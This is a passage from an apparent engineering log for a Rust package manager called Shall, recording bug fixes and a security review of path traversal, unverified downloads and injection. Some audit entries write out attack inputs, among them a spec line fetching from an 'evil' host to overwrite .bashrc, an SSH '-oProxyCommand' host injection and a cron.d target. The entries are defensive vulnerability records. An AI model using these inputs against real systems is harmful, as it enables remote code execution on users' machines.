  `let _ = spawn_blocking(|| state_snapshot.save()).await.map_err(…)?` — the `?` catches only the task
  panic; the `let _ =` discards `save()`'s own `Result`. A disk-write failure (full/read-only/permission)
  is swallowed: the package is installed and in memory but never recorded, so the next `sync` treats it
  as unmanaged drift. The sibling save at `sync/mod.rs:136` propagates correctly with `??`. Fix: `?` → `??`.

  **DONE 2026-07-19.** Exactly as written: `let _ = ... ?` became `... ??`, so a failed state
  write now propagates instead of leaving the package installed, in memory, and unrecorded.

- **R21 — File-backed backends report removal success when the file delete failed.** `github.rs:347-359`
  (and the same shape in `web.rs:260-268`, `appimage.rs:143`,`:176-177`): `remove()` drops the package
  from Shall state, then best-effort deletes the binary and install dir with `let _ =`, logs "Purged",
  saves state, returns `Ok`. If the delete fails — locked binary (common on Windows), permission denied
  — the package vanishes from Shall's view but the executable stays on disk and on PATH, and since
  queries read from Shall state it becomes invisible drift no `sync` catches. Fix across all three
  backends: surface the delete failure — warn and do not record it as a clean removal; better, return
  the error so state is not updated as if the package is gone.

  **DONE 2026-07-19.** One shared `utils::file::remove_deployed_path` rather than the same logic
  three times: it treats `NotFound` as success (the goal is "not on disk") and returns the path and
  OS error otherwise. All three `remove()` paths now collect per-package failures, **put the record
  back into state when a delete failed** - so the package stays visible to Shall and to the next
  `sync` instead of becoming drift nothing can see - and return `Err` naming what is still
  installed. The `appimage.rs:143` site the entry also names is on the *install* path (clearing a
  stale link before making the new one); it now surfaces its failure too, since a silent failure
  there records a package whose link still points at the previous version.

- **R22 — Prune counts IDs as deleted even when the delete failed.** `snapshot.rs:506-514` logs a
  failed `p.delete(id)` at `debug!` only and returns the full `doomed` list; `app/generation.rs:387`
  does `let _ = tokio::fs::remove_file(self.path_for(id)).await` and returns the full `doomed`. The
  caller prints "pruned N", so a snapshot/generation the delete couldn't remove is still reported gone
  — a said-so, not a done. Fix: return only the IDs actually deleted, and surface the failures.

  **DONE 2026-07-19 for snapshots; the generation half no longer exists.** `prune_with_policy`
  returns only the ids whose `delete` succeeded, and `warn!`s the failures with the OS error and
  the count still on disk. `app/generation.rs` - the entry's second citation - was deleted in Phase
  4 when history moved to git, so there is nothing there to fix.

- **R23 — Rollback misses a node aborted mid-mutation, and the WAL net lapses after 4h (hardening).**
  On a node failure with auto-rollback, the transaction does `abort_all()` then `rollback()`
  (`transaction.rs:264-265`), but `rollback()` compensates only `self.history` — nodes that *completed*
  (`:241`). A sibling aborted mid-`remove` already ran the OS removal yet never entered `history`, so
  rollback won't reinstall it. The catch is the WAL: that node stays `InProgress`, so the next `sync`
  auto-heals it — **except** `journal.cleanup()` flips `InProgress` entries older than 4h to `Abandoned`
  (`journal.rs:263-271`), after which recovery no longer fires. Narrow (needs abort mid-mutation + no
  sync within 4h + cleanup), so low severity, but a real hole. Harden: either have rollback also
  compensate started-but-not-completed nodes, or make an `Abandoned` entry still trigger a heal/warn
  rather than dropping it from recovery.

  **DONE 2026-07-19 - the second option.** `get_incomplete_actions` and `needs_recovery` now
  include `Abandoned`, so a crash aged out at 4h is still healed instead of dropped. The first
  option (compensating started-but-not-completed nodes in `rollback`) was rejected because the
  transaction cannot know whether an aborted node's OS mutation ran; the WAL can, and it is
  already the authority `heal` reads. **The `ActionStatus::Abandoned` doc comment said "no longer
  healable" and the `get_incomplete_actions` comment spelled the hole out in full** - the bug was
  documented in the code before it was found in review. Both comments now state the rule that
  holds. Covered by `an_aged_out_crash_is_still_healable`.

### Security — the 2026-07-17 review pass (ALL SEVEN CLOSED; kept for the reasoning)

> **DEFERRED BY THE OWNER (2026-07-17): SEC1–SEC6 are consciously parked, to be decided and
> fixed in a later dedicated pass — not forgotten.** The owner reviewed a proposed decision batch
> (SEC1 traversal confinement, SEC2 download strictness, SEC3/SEC6 path confinement, SEC4/SEC5
> injection hardening) and chose to handle them later. **Do not implement SEC1–SEC6 until that
> pass.** Already resolved and out of this set: **SEC7** (dead Lua code-exec path — deleted) and
> the **SEC3 panic** (bare `~` out-of-bounds slice — fixed). **Every approach SEC1–SEC6 is now
> decided** (see their entries) — implementation still waits for the pass, except for the
> **no-escape-hatch batch (SEC4, SEC5, SEC6)**, which trades nothing away and is cleared to land
> early, together. SEC3 is decided as **won't-fix**: `@target` stays unconfined, and only its
> outside-home confirmation is to be built.
>
> **The early batch LANDED 2026-07-19: SEC4, SEC5 and SEC6 are built, each with tests, suite
> green and clippy silent.** Read each entry for what was built — **SEC5's `id` half deviates
> from the ruling's letter and its entry says how and why.**
>
> **The deferred pass then LANDED too, and this paragraph said otherwise until 2026-07-22.**
> **SEC1** (`@bin` confinement, `[guard] confine_bin`, default on) and **SEC2** (HTTPS +
> checksum by default) landed 2026-07-19; **SEC3's** outside-home confirmation landed in the
> eighth session, asked in `reconcile` before the repo phase. **Nothing in SEC1–SEC6 is now
> unimplemented** — which is what the head of this document has said since, while these three
> lines still read "nothing in the deferred set was touched." A status line that outlives its
> status is the same failure as a check that cannot fail: it reports safely and is not read
> again.

Unlike R1–R23 above (owner-approved fixes), these were recorded vulnerabilities held back from
implementation until the owner ruled on the approach. **All seven are now closed** (re-checked
2026-07-26): SEC1 (`[guard] confine_bin`, default on) and SEC2 (HTTPS + checksum by default, with
`@allow_http` and `@unverified` as separate opt-outs that never imply each other) landed
2026-07-19; SEC4–SEC6 landed the same day; SEC7 was deleted as dead code; **SEC3's confinement
half is ruled won't-fix** — `@target` stays unconfined because placing files outside `$HOME` is
the feature — and only its outside-home confirmation was built. Nothing in this section is owed.
The entries stay because each records the exploit and the reasoning behind the shape of the
defence, and the next `@`-option that reaches the filesystem will need both. A pass 5
security review confirmed the core is sound — every package-manager command is built as argv
(no `sh -c`, no `format!`-into-shell), the II.12 hook-approval ledger is enforced on every
hook-exec path, sudo is argv not a string, and archive extraction rejects `..`/absolute members.
The problems are in the download/link backends, where a pasted `web:`/`appimage:`/`github:`/`link:`
spec carries untrusted URLs and `@`-options to the filesystem with no validation.

- **SEC1 — VERY SERIOUS. `@bin` path traversal → code execution on next login (web backend).**
  `bin_name` comes straight from the `@bin=` option, unsanitized, and is joined into
  `~/.local/bin/<bin_name>` (`web.rs:168-178`); Shall then removes whatever sits at that path and
  symlinks it to the downloaded, attacker-controlled file (`web.rs:209-226`). The value is never
  validated — the grammar checks only the option *key* (`config/grammar/options.rs`), not the value.
  **Exploit, one pasted line:** `web:http://evil/payload @bin=../../.bashrc` resolves the destination
  to `~/.bashrc` and drops a symlink there pointing at the attacker's file; the next shell start
  sources it and runs code. `@bin=../../.ssh/authorized_keys`, `../../.config/autostart/x.desktop`,
  `../../.config/systemd/user/…` all work identically. It is user-level (not root), but it is a clean
  single-line RCE from a copied install spec, and it fires **even when the download is HTTPS and
  checksummed** — the traversal is in the destination, not the source. Reachable, high confidence.
  ~~**Solution TBD.**~~ **DECIDED 2026-07-17 (owner): resolve the final destination and refuse it if
  it escapes `~/.local/bin`.** Gated by a config key that turns the protection on and off; on by
  default. Off restores today's unchecked behaviour — the escape hatch is the user's to open.
  **BUILT 2026-07-21** (the owner opened the pass). `utils::bin_destination` is the one place a
  PATH destination is built from a name, and it refuses any name carrying a path separator, `..`,
  an absolute path or nothing at all — refuses rather than normalises, because "what does
  `a/../b` mean" has a different answer on every filesystem and none is worth being wrong about.
  `[guard] confine_bin` (default true) is the key. All three download backends call it, and it
  also absorbed the three copies of the Windows `.exe` suffixing they each carried.

  **Honest correction, found while building it: the exploit as written was already dead.**
  `@bin` is refused on `web` — not by anything security-motivated, but by VIII.2's artifact-option
  validation (2026-07-20), which allows `@bin` only on a backend that resolves one name to several
  files, and `web:URL` names exactly one. So `web:…@bin=../../.bashrc` has been a parse error since
  that landed, and web.rs's `options.get("bin")` was a dead branch (now deleted). What this item
  actually closes is the *residual* traversal — the name derived from the URL's last path segment,
  and github's repo name — and, more to the point, it makes the confinement structural, so the next
  backend that deploys to PATH cannot reintroduce it. **A vulnerability closed by accident is
  closed until somebody accidentally reopens it.**

- **SEC2 — SERIOUS. Download-and-execute with no integrity check; plaintext HTTP allowed
  (appimage/web).** `appimage.rs:108-148`: `url = spec.name`, `client.get(url)` accepts any `http://`
  URL, writes the response, `chmod 0o755`, and symlinks it into `~/.local/bin` — with **no checksum
  option at all** for appimage. `appimage:http://evil/foo.AppImage` places an attacker-controlled,
  network-fetched executable on PATH with zero verification; running `foo` later is RCE. `web.rs`
  has the same download→`0o755`→PATH flow, but `@sha256` is *optional* and `http://` is accepted, so
  a bare `web:` spec is download-and-run-unverified. `github.rs` is the same optional-checksum pattern
  but over HTTPS to api.github.com (lower risk). `core/security.rs::verify_checksum` is correct — the
  gap is that nothing forces it to run and nothing forbids `http://`; reqwest also follows up to 10
  redirects, so an `https://` seed can be bounced to `http://`. Reachable, high confidence.
  ~~**Solution TBD.**~~ **DECIDED 2026-07-19 (owner): a remote download is HTTPS and checksummed by
  default; each relaxation is a separate opt-out, and the opt-out lives on the individual spec line —
  there is no config key that disarms the class.** Three rules, for `web:`/`appimage:`/`github:`:

  1. **The URL must be `https://`.** Opt out per spec with the bare flag `@allow_http`.
  2. **No downgrade across redirects.** The scheme check applies to the URL actually fetched, not
     just the one that was typed — an `https://` seed that lands on `http://` is refused. Cheapest
     correct form is to check every hop, which also covers the middle of a redirect chain; the
     binding requirement is that the *final* download is what gets verified. Same `@allow_http` opt-out.
  3. **A checksum is required.** Opt out per spec with the bare flag `@unverified`.

  `@allow_http` and `@unverified` are **separate flags and never imply each other** — allowing plain
  HTTP for a host that only serves HTTP must not silently also drop the checksum, and that combination
  is exactly the one where the checksum is doing the most work.

  Consequences to implement in the pass:
  - `appimage` has **no `@sha256` option at all** today. The option must be added, not merely enforced.
  - `appimage` must be wired into `core/security.rs::verify_checksum`; `web`/`github` already call it,
    and only the "required" half changes for them.
  - An install that used `@unverified` is **recorded as unverified in the registry** and shown as such
    by `status`. Once the install finishes, a checksummed and an unchecksummed binary are otherwise
    indistinguishable, and the flag is only a real decision if it stays visible after the fact.
  - The bare-flag form already parses (`config/grammar/options.rs`, `@hold` → `"true"`); no grammar
    change is needed, only the II.2 option table.

  *Why per-spec and not a config key:* a global "require checksums" switch with an off position gets
  turned off once, by the first person who hits a publisher that doesn't publish hashes, and never
  gets turned back on — leaving a system that looks protected and isn't. A per-line flag has to be
  written for each spec that needs it, and it stays in the config file where the next reader sees it.
  This is the same shape as SEC1's decided escape hatch: refuse by default, and the opening is the
  user's to make explicitly. **BUILT 2026-07-21** (the owner opened the pass), in `core/download.rs`
  — one module, so the three backends cannot drift on what "verified" means. `@allow_http` and
  `@unverified` are in II.2's option table and refused by name on any backend where they would
  say nothing, because an option nobody reads is a line that does nothing. **Widened 2026-07-28
  (Q5):** the two are checked apart — `@allow_http` against `capability::downloads`, `@unverified`
  against `capability::accepts_unverified`, which also holds the managers that verify a signature
  themselves. helm is the first, and there `@unverified` becomes `--verify=false`.
  appimage gained checksum verification, run **before** the `chmod 0755`, so an unverified file
  never exists as an executable even briefly; on a mismatch the download is deleted rather than
  left on disk. `status` lists every package installed with `@unverified`, for as long as it is
  installed — after the fact a checksummed binary and an unchecksummed one are indistinguishable,
  so the flag is only a real decision if it stays visible.

  **`github:` is exempt from the checksum half — RULED 2026-07-21 (owner), and it is a collision
  between two decisions, not an omission.** This entry (2026-07-19) says all three backends require
  a checksum. VIII.2 (2026-07-20, one day later) makes a hand-written `@sha256` on `github:` legal
  *only* when the line pins exactly one format, because one release ships a `.deb`, an `.rpm` and a
  tarball and one hash cannot verify all of them — and puts github's integrity in
  `locks/github.toml` instead. Requiring a checksum there would therefore force `@formats=` onto
  every github line or push everyone to write `@unverified`, which turns the flag into noise rather
  than a decision. *(Options offered: the lock is github's checksum; require it and live with
  VIII.2's limits; or a first-run confirmation prompt.)* The owner chose the lock. **The HTTPS half
  still applies to github**, on every redirect hop — its asset URLs redirect to a CDN, and the hop
  is exactly where a promised HTTPS download stops being one.

  Not covered by this decision: HTTPS and checksums do **not** address SEC1 — that traversal is in the
  `@bin` destination, not the source, and a fully verified HTTPS download still lands wherever `@bin`
  points. The two fixes are independent; landing this one does not close that one.

- **SEC3 — `@target` (link backend) has no path confinement, and a bare `~` panics.** `link.rs:225-231`
  uses `@target` raw: `~`-prefixed → `home_dir().join(&target_str[2..])`, otherwise
  `PathBuf::from(target_str)` (any absolute path). `link:/src @target=/etc/cron.d/x` places/symlinks a
  file wherever the value points (whatever the user can write). This is closer to the link backend's
  stated purpose (placing dotfiles/managed files) than SEC1's traversal, so the question is whether to
  confine it at all — an explicit decision, not a clear exploit. Separately a robustness bug:
  `&target_str[2..]` on a bare `"~"` (len 1) is an out-of-bounds slice → **panic** on a malformed spec,
  and `"~x"` silently drops the `x` (use `strip_prefix("~/")`, guard the length). ~~**Solution TBD.**~~
  **Panic half FIXED 2026-07-17** (`strip_prefix("~/")`; bare `~` → home dir).

  **Confinement half DECIDED 2026-07-19 (owner): do not confine `@target`. SEC3 is closed —
  no path allowlist, now or in the security pass.** An arbitrary destination *is* the link
  backend's purpose: `~/.gitconfig`, `~/.config/nvim/`, `/etc/…` are the intended uses, so an
  allowlist would be removing the feature, and the escape hatch added to compensate would make
  the list decoration. This is the line between SEC3 and SEC1: `@bin` names a file *inside*
  `~/.local/bin` and traversal makes it mean something else — a gap between what the user typed
  and where the file lands. `@target=/etc/cron.d/x` has no such gap; it says exactly what it does.

  One addition, and it is the whole of the fix: **a `@target` that resolves outside the home
  directory prompts for confirmation on first install** — a confirmation, not a refusal, and not
  gated by a config key. Free for the dotfiles case (all under `~`), and it puts a beat between a
  pasted spec line and a system path. This is the only part of SEC3 the security pass implements.
  **BUILT 2026-07-21.** Asked in `reconcile`, before the repo phase and before any package is
  touched, because that is the one function that applies extras at all — a `link:` line never
  enters the package graph, so a check placed beside the guard would have been in a code path
  `link:` does not travel. `--dry-run` prints the destinations and says a real run would ask;
  `--yes` proceeds (this is a confirmation, not the guard); a non-interactive shell without
  `--yes` is an error naming the count, not a hang. Install and confirmation resolve `@target`
  through one function (`backends::link::resolve_target`) — two resolutions is a run that
  confirms one destination and writes another.

  **"First install" is asked of the destination, not of the ledger.** `locks/extras.toml` keys a
  link by its *source*, so a line whose `@target` was edited from `~/.gitconfig` to a system path
  is the same ledger entry it always was — the first version of this asked the ledger and was
  silent on exactly the edit worth asking about. A destination that is not there yet is the run
  that creates it.

- **SEC4 — SSH host argument injection (fleet), semi-trusted input.** `fleet.rs:24-28` passes `host`
  to `ssh` with no `--` separator: `.arg("-o").arg("BatchMode=yes").arg(host).arg(remote_cmd)`. A host
  like `-oProxyCommand=<cmd>` or `-oPermitLocalCommand=…` is parsed by ssh as an option and runs a
  command on the **local** machine. The `remote_cmd` side is a Shall constant (`shall status --json` /
  `shall sync -y`), so only `host` is the vector. Hosts come from the user's own `fleet_hosts` config
  or CLI (semi-trusted), so lower severity — but a fleet list from a shared/generated source makes it
  reachable. ~~**Solution TBD.**~~ **DECIDED 2026-07-19 (owner): do both halves — reject the input
  *and* terminate the option list.** **BUILT 2026-07-19 — both halves.** `check_host` refuses any
  host beginning with `-` and is called from `ssh_capture` (so no call site can skip it) *and* over
  the whole resolved host list in `fleet()` before the first connection, which is what turns a
  silent local command into one error naming the host. `--` sits after the `-o BatchMode=yes` pair.
  Test: `a_host_that_looks_like_an_ssh_option_is_refused`. They are not alternatives:

  1. **Refuse a host beginning with `-`**, where the host list is read (both the CLI argument and
     `fleet_hosts`). This is the half that produces a comprehensible error instead of a silent
     local command.
  2. **Pass `--` before `host`** in `ssh_capture`. Defence in depth against a future second call
     site that skips the validation. It must sit *after* the `-o BatchMode=yes` pair:
     `.arg("-o").arg("BatchMode=yes").arg("--").arg(host).arg(remote_cmd)`.

  `ssh_capture` (`fleet.rs:22`) is currently the only spawn of `ssh` in the tree and both `fleet`
  call sites (`:88`, `:159`) go through it, so rule 2 is a one-line change today. Rule 1 is what
  keeps that true: a guard on one call site is a guard on nothing.

  **No config key, no per-spec opt-out, no escape hatch.** This is the one item in SEC1–SEC6 with
  nothing to trade away — there is no legitimate host named `-oProxyCommand=…`, so refusing it costs
  no real usage. It therefore needs none of the machinery SEC1 and SEC2 do, and may land ahead of
  the dedicated security pass rather than inside it.

- **SEC5 — Latent PowerShell injection in snapshot ops (Windows, elevated).** `snapshot.rs` builds
  PowerShell by interpolation and runs it via `-Command` with elevation: `Checkpoint-Computer
  -Description 'Shall: {label}'` (`:344` — a `'` in label escapes the quote), and `DeleteStatus({id})`
  / `Restore-Computer -RestorePoint {id}` with `id` interpolated **unquoted** (`:384`,`:392`). Traced:
  `label` is always a compile-time constant (`pre_sync`, `pre_upgrade`, `purge-undeclared`, `pre_canary`)
  and `id` comes from the system's own `SequenceNumber` via list/bisect/canary/undo — **not currently
  attacker-reachable**, so this is latent, not live. But the day any command lets a user pass a
  snapshot label or id straight through, it becomes an elevated-PowerShell injection.
  **Approach decided (2026-07-19); BUILT 2026-07-19 — make both values untypeable as injection
  rather than validating them:**
  1. **`id` becomes `u32`, not a string.** Parse the `SequenceNumber` at the boundary where Windows
     returns it and keep it typed through list/bisect/canary/undo. That closes `:384`/`:392` with no
     validation logic to forget at a future call site — the type is the guard.
  2. **`label` becomes an enum**, not a `&str`. There are exactly four values (`pre_sync`,
     `pre_upgrade`, `purge-undeclared`, `pre_canary`); an enum with `as_str()` means no caller — a
     future `--label` flag included — can reach `:344`'s interpolation with a quote in hand.

  Both are pure hardening: no behaviour change, no config key, no escape hatch. By the SEC4 argument
  (nothing to trade away) **the owner cleared this to land ahead of the pass (2026-07-19)**, in one
  batch with SEC4 and SEC6.

  **What was built, and the one place it departs from the ruling above.** `SnapshotLabel` is an enum
  with the four values and an `as_str()`; `SnapshotProvider::create` takes it, so no caller can reach
  `:344` with a quote (rule 2, as written). **Rule 1 was implemented as a parse at the Windows
  boundary rather than a `u32` threaded through `Snapshot`, and that is a deviation worth reading.**
  `Snapshot.id` is one field shared by four providers, and the other three have genuinely
  non-numeric ids — btrfs `shall_pre_…`, zfs `dataset@shall_…`, timeshift a comment string. Typing
  the field `u32` would have made the id meaningless for three of the four, so the number is parsed
  where Windows produces it (`list` reads `SequenceNumber` as a number and drops a restore point
  that has none) and again where it is consumed (`sequence_number()` in `delete`/`restore`). **The
  binding property the ruling asked for holds — nothing but a `u32` reaches either interpolation —
  but "keep it typed through list/bisect/canary/undo" is not literally what the code does**, and a
  future reader looking for a `u32` on the struct will not find one. Tests:
  `a_restore_point_id_that_is_not_a_number_never_reaches_powershell`,
  `every_snapshot_label_is_a_fixed_string`.

- **SEC6 — Module name traversal via `--name` (low).** `layout.rs:102-103`: `module_file(name)` =
  `modules_dir().join(format!("{}.txt", name.to_lowercase()))`. `module add --name ../../foo` writes
  the remote-fetched body to `modules_dir()/../../foo.txt`, up out of `modules/`. Bounded: the forced
  `.txt` suffix defuses most sensitive targets, `refuse_overwrite` (`main.rs:1383`) blocks clobbering
  existing files, and `--name` is user-typed (the `github:`/URL default can't inject a `/`). Low
  severity. ~~**Solution TBD.**~~ **DECIDED 2026-07-19 (owner): a `ModuleName` newtype whose only
  constructor validates, and `module_file` takes that type instead of `&str`.** **BUILT 2026-07-19**
  — `ModuleName` lives in `model/layout.rs` beside the function that requires it; `module_file` takes
  `&ModuleName`, so the check cannot be lost at a call site. It lowercases once, at construction, so
  II.3's "the filename is the name, lowercased" happens in one place instead of at every join.
  `Target::Module` holds a `ModuleName` (validated in `Target::parse`, which already returned
  `Result`), `ModuleLoader::read` validates so a `use ../../foo` in a module file is a grammar error
  naming the file and line, and `ModuleName::literal` covers the three `Landing` names fixed in the
  source. `resolve.rs`'s set-math atom check now reads "is this a valid module name that is a file?"
  — a name that cannot be a module falls through to the package parse, which is where `(Work | jq)`
  was always meant to land. Tests: `a_module_name_cannot_climb_out_of_the_modules_folder`,
  `a_module_name_is_lowercased_once_at_construction`. SEC6 is SEC4-shaped,
  not SEC1-shaped — there is no legitimate module named `../../foo`, so there is **no config key and
  no opt-out**, and it lands early with SEC4 and SEC5.

  1. **The guard is the type, not the call site.** Eight callers reach `module_file`
     (`main.rs:1348`,`:1355`,`:1383`, `edit.rs:38`,`:574`, `modules.rs:40`, `resolve.rs:367`), and a
     guard on one of them is a guard on nothing. `module_file` returns a `PathBuf` and cannot fail,
     so validation cannot live inside it; it moves to the constructor, and every present and future
     caller has to pass through it. Same shape as SEC5's `id: u32` and `label` enum.
  2. **The rule is II.5's rule, spelled out:** non-empty, and after `to_lowercase()` only
     `[a-z0-9_-]`. That is stricter than "reject path separators" — it also rules out `.`, which
     kills `..` and the second extension in one stroke, rather than enumerating separators and
     hoping the list is complete.
  3. **The error teaches the rule**, per II.5: *"`../../foo` is not a module name — modules are
     lowercase letters, digits, `-` and `_`."*

  The `.txt` suffix, `refuse_overwrite` (`main.rs:1383`) and the separator-free URL-derived default
  are what make this low severity today. None of them is the guard; all three are accidents of the
  current call sites, and the newtype is what stops the next call site from losing them.

- **SEC7 — DONE, 2026-07-17.** `LuaHooks::render_template` deleted (and the now-unused `regex::Regex`
  import). Verified zero callers first — the only `.render_template(` in the tree is the link
  backend's Tera renderer. `cargo check --lib`/`--bin` clean, no warnings. *(Original finding:)*
  **Delete the dead, ungated Lua code-exec path (`LuaHooks::render_template`).** `hooks.rs:220`
  evaluates arbitrary `{{ … }}` as **Lua** with no approval-ledger check, and `setup_lua_sandbox`
  leaves `os`/`io`/`os.execute` intact — full code execution. The only `.render_template(` caller in
  the tree is `link.rs:271`, which resolves to the link backend's **Tera** renderer (`link.rs:94`,
  safe); nothing calls the Lua one. It is dead today but a loaded gun: wire it to file content and it
  is ungated RCE. Unlike SEC1–SEC6 this is not solution-TBD — per NO-LEGACY it is a straight **delete**
  (Tera is the live renderer). Remove `LuaHooks::render_template` (and any Lua-eval-for-templating
  scaffolding that exists only to serve it). The hook-execution path — Lua/Rhai/`#!` hooks gated by
  the II.12 ledger — is a separate, correct feature and stays.

## Phase 6 — The five containers

`DISTROS="ubuntu fedora arch alpine tools" ./docker/integration/run.sh jq`

Owed from the last sprint; not run since Stage 2.

## Phase 7 — Extensibility, parity, and the rehearsal (approved 2026-07-23)

**Parts XI–XIII are a plan, not a record.** The owner's instruction on the day they were written
was that the point is not what the document says but what gets built, so the approved items are
listed here, in Part III, where the work lives — and each carries the one command that shows it
is done.

**Status, re-derived from the tree 2026-07-26: 7a–7d and 7f–7o are BUILT; 7e is half-built (the
adapter table exists, only the `gsettings` row ships); 7p is not started.** Each done item below
names the commit and the file that proves it.

**The theme is that Shall stops being a fixed set of things it knows how to do.** Three axes of
extension already half-exist and are finished here: conditions are user-programmable (Part IX's
providers — built), backends are user-programmable (the onboarder — built, and no longer marooned
on one machine: 7a moved the definitions into the config repo), and actions become
user-programmable (`exec:` — **built**, 7b/`b772b71`, with `@undo=` in `413c3a0`). With all
three, a user adds a capability Shall has never heard of without touching the binary. **All three
legs are now standing** — which is what makes 7p, the fourth surface (providers), the item that
finishes the argument rather than opens it.

**Order is by dependency and by blast radius, not by size.**

**7a — Custom backends move into the config repo, and gain a separate `binary` (XIII.2, XIII.12,
U1, U2, U16).** Two changes to one file, done together because they touch the same loader and
the same trust question. The definition travels with the config or the config is not portable;
and `name` stops being forced to equal the executable, which turns the onboarder from "teach
Shall a package manager" into "teach Shall a noun". A definition in a shared repo is argv a
shared repo can execute, so it inherits II.12's hook model rather than getting its own.
**Exit:** a repo carrying a `[[backend]]` definition resolves and installs that backend's
package **on a machine that has never seen the file**; a definition whose `name` and `binary`
differ (`firewall` → `ufw`) installs, lists and removes; and the machine-local path is gone from
the tree (`grep -rn "custom_backends" src/` finds one loader, not two).

**DONE 2026-07-23.** All three exit clauses are asserted by unit tests, and the grep finds one
loader. **What the exit does not say and the work required:** the definition is approved through
the hook ledger before it registers, so "a machine that has never seen the file" means clone →
`shall lock` → `sync`, exactly as a repo carrying hooks does. **One ledger identity for the whole
file**, because a per-definition identity would let an added `[[backend]]` — the whole attack —
pass unnoticed. The check is at load rather than at the sync gate: a registered backend is
reachable from `search` and `list`, which no sync guards.

**The `name`/`binary` split went through `ManagerConfig`, not just the onboarder**, so there is
one answer to "what program does this backend run" and the built-ins are the `binary: None` case
of it rather than a second rule. Every command position in `generic.rs` asks
`GenericBackendCore::binary()` now; the label positions (the `backend` field on a parsed package,
the choco/scoop/winget identity check) still ask `name`, which is the distinction the split
exists to make. **U16 is refused, not decided**: a `binary` naming a path is skipped with a
message, because allowing it later is additive and allowing it now answers an open question in
code.

**7b — `exec:`, conditioned by `when`, locked by content hash (XIII.3).** No `@unless=`, no
`@creates=` — the condition is a `when` over a provider variable, and the state is
`locks/exec.toml` keyed by the hash of the script with a run count. **Exit:** a script runs once,
does not run on the next sync, runs again after one byte of it changes, and `plan` prints the
hash, the count and the decision before any of it happens.

**DONE 2026-07-24. Every clause of the exit was driven against the real binary**, not only the
suite: `plan` printed `sha256:f7cba99726d4 — will run`; the sync ran it and wrote count 1; the
next sync printed *"already run 1 time(s), ceiling 1; will not run"*; one byte changed the hash
and it ran again, leaving two rows of count 1.

**One rule the entry did not name, and it is not optional: `exec:` goes through II.12's approval
ledger.** II.12 says *"hash everything, including your own scripts — one rule, no exceptions"*
and *"the ledger is the only thing between a pulled config and a shell"*; an `exec:` line is
literally a shell from a pulled config, so it is approved by `shall lock` or it does not run, and
**`-y` cannot approve** (verified: `sync -y` on an unapproved script exits with the refusal).
The two ledgers answer different questions and are keyed differently on purpose — `locks/hooks.toml`
by declared path (*is this allowed to run?*), `locks/exec.toml` by content (*has this already
run?*). A script edited after approval is therefore both unapproved and un-run, which is the pair
you want.

**Not built when 7b landed, and why:** `@undo=` and dropping the lock row when a line is deleted.
Both were **U3**, which was **ruled 2026-07-24 and `@undo=` shipped in `413c3a0`** — removing a
line runs `@undo=` if it carries one, and otherwise drops the record and says so. The row is
*never* dropped, which is the safe direction — the
expensive bug XIII.3 warns about is a dropped row making a flapping condition re-run the script,
whereas a row left behind for a deleted line is an unused entry that does nothing. An orphan-row
GC needs the resolver to report `when`-false exec hashes so it can tell "condition off" from
"line deleted", and that distinction is exactly what U3 governs.

**`exec:` is excluded from the extras teardown by name** (`extra_key` returns `None`), with a
test asserting it: wiring a verb into a ledger built for nouns is how the un-enrol bug gets in
through the back door.

**7c — Backend bootstrap (XIII.9, U10). DONE 2026-07-24** (`ed0d996`). The declared-and-missing
manager is obtainable, by asking first and then doing it: `adapters/bootstrap.toml` carries
`[[bootstrap]]` rows (`model/bootstrap.rs`), read through II.12's approval ledger like every
other `adapters/` file, and `App::offer_bootstrap` (`main.rs:577`) prints the command in full and
confirms before running it — never inform-and-leave, never act unasked (P8). **Exit:** on a
machine with no Homebrew, a config declaring `brew:` explains what it would run, and — on yes —
the next sync installs the package.

**7d — `sync --locked` (XIII.10, U11). DONE 2026-07-24** (`2060d4b`), **and generalised past the
question that was asked.** U11 asked whether `watch` implies `--locked`; the answer is that it is
not a watch question. `sync` itself now defaults to the recorded version, `watch` is sync with
nobody watching and inherits it, and moving forward is `--upgrade`. It was a live defect, not a
missing feature: `locks/versions.json` was read **only** under `sync --locked`, so a machine
rebuilt from a config installed whatever upstream had published that morning — the exact
reproducibility claim the lock exists to make. **Exit:** a machine whose index has moved on fails
with the package, the locked version and the offered one, and changes nothing.

**7e — `setting:` works everywhere, not on one desktop (XIII.4, U5, K7, K17, P7). HALF BUILT —
the mechanism landed, the rows did not.** Built: K17's adapter table
(`backends/setting_stores.toml`, parsed by the loader a user's own row goes through) and U19's
`@scope=user|system` (`model/scope.rs`, `8c2ec0b`). **Not built: every row but one.** The shipped
table holds `gsettings` and nothing else — which is the state the ruling below was written to
end, so the item is not closed by the mechanism existing. Ruled
2026-07-23: **`gsettings` is a stage, not the answer**, and the only adapter that exists is the
one store the owner does not run. `setting:` adapts to whatever the machine is actually running —
the list below is a priority order, not the set.

**K17 ruled 2026-07-23: adapters are a table, and the built-ins are rows in it.** Adding a store
is a plugin, not a Shall release. `gsettings` stops being special and goes through the same path,
because an adapter mechanism the built-ins bypass is one nobody has tested. **That work precedes
every adapter below** — the second adapter is where the shape sets, and four hard-coded arms
nobody can extend is the shape this ruling exists to prevent.

1. **Windows registry.** `HKCU` or `HKLM` was **U19**, and it is **answered and built**
   (`8c2ec0b`, `model/scope.rs`): `@scope=user|system` is asked on the three statements where it
   can vary — `setting:`, `link:`, `shim:` — and defaults to whatever the underlying store does
   anyway, so `@scope=` is written only to override. Writing the default is not an error. **The
   ruling is done; the registry row itself is not written.**
2. **KDE** — `kreadconfig`/`kwriteconfig`. Ini files with no schema, so *reading the current
   value* is the hard half, and it is the half X.4 requires.
3. **COSMIC** — the file tree under `~/.config/cosmic/`, one file per key.
4. **Hyprland — decide whether it is a `setting:` at all.** Its truth is a text config file, not
   a key-value store, and `hyprctl getoption` reports a runtime value that can disagree with it.
   A `setting:` line there means Shall owning individual lines inside a file it did not write,
   which no other adapter does and which `link:` already covers at whole-file granularity.

**A store with no adapter stays a named error, never a silent skip.** That refusal is what lets
these land one at a time.

**Exit:** a `setting:` line sets a value in a store Shall does not have compiled-in support for,
a second sync is a no-op, and removing the line restores the default — the same three proofs the
gsettings adapter passed, on a store nobody shipped an enum arm for.

**7f — Health-checked upgrades (XIII.5, U7). DONE 2026-07-24.** `@health=` on a line and a
`health` list in `preferences.toml`, one revert path; a declared check with no snapshot provider
refuses before the change (V.65). The dead `@check=` branch was deleted with it. **Exit:** an upgrade whose `@health=` command
fails restores the snapshot, and says so in those words; with no snapshot provider it fails
loudly and says it cannot revert, before it starts.

**7g — The kernel/DKMS rebuild (XIII.1). DONE 2026-07-24, verified against real DKMS in a
container** — a forced `linux-headers-generic` install drove `dkms autoinstall`, and a
